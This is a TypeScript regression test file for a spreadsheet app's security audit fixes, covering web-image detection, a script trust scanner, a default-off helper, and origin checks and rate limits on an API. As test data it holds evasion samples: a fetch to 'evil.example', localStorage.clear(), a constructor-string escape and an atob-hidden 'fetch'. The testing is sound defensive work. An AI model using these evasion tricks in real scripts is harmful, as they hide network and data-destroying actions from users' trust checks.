// Regression tests for the security problems found in the failure-point audit (SEC2–SEC8).
import { describe, it, expect } from 'vitest';
import { activeContent, scriptCapabilities } from '../../security/trust';
import { assistAllowed } from '../../macros/assist';
import handler, { allow, RATE } from '../../../api/understand';
import { createWorkbook } from '../workbook';
import type { Workbook } from '../types';

const withCells = (cells: string[]): Workbook => {
  const wb = createWorkbook();
  wb.sheets[0] = { ...wb.sheets[0], rows: cells.map(c => [c]) };
  return wb;
};

describe('audit: security', () => {
  it('counts every web picture, however its address is written (SEC2, SEC3)', () => {
    for (const f of ['=IMAGE(A1)', '=IMAGE("ht"&"tps://x.example/a.png")', '=IMAGE("https://x.example/?"&A1)']) {
      expect(activeContent(withCells([f])).map(i => i.kind), f).toContain('web-images');
    }
    expect(activeContent(withCells(['=IMAGE("data:image/png;base64,AAAA")']))).toEqual([]);
  });
  it('does not let a # or // inside a string hide code from the trust list (SEC4)', () => {
    expect(scriptCapabilities('const s = "#"; await fetch("https://evil.example")')).toContain('network');
    expect(scriptCapabilities('const s = "//"; localStorage.clear()')).toContain('storage');
    expect(scriptCapabilities('const f = globalThis; f')).toContain('page');
    expect(scriptCapabilities('const g = sheet["con" + "structor"]')).toContain('page');
    expect(scriptCapabilities('const k = atob("ZmV0Y2g=")')).toContain('page');
    expect(scriptCapabilities('sheet.getValue("A1")')).toEqual(['read']);
  });
  it('keeps the online helper off until the person turns it on (SEC7)', () => {
    expect(assistAllowed()).toBe(false);
  });
  it('turns away scripts and limits how often one address asks (SEC8)', async () => {
    (globalThis as { process: { env: Record<string, string> } }).process.env.GEMINI_API_KEY = 'test';
    try {
      const post = (headers: Record<string, string>) => handler(new Request('https://meebi.example/api/understand', { method: 'POST', headers: { 'content-type': 'application/json', ...headers }, body: '{"sentence":"x"}' }));
      expect((await post({})).status).toBe(403);
      expect((await post({ origin: 'https://evil.example' })).status).toBe(403);
      expect((await post({ origin: 'https://meebi.example', 'sec-fetch-site': 'cross-site' })).status).toBe(403);
    } finally { delete (globalThis as { process: { env: Record<string, string> } }).process.env.GEMINI_API_KEY; }
    const t = 1_000_000_000_000;
    for (let i = 0; i < RATE.perMinute; i++) expect(allow('1.2.3.4', t)).toBe(true);
    expect(allow('1.2.3.4', t)).toBe(false);
    expect(allow('5.6.7.8', t)).toBe(true);
    expect(allow('1.2.3.4', t + 61_000)).toBe(true);
  });
});
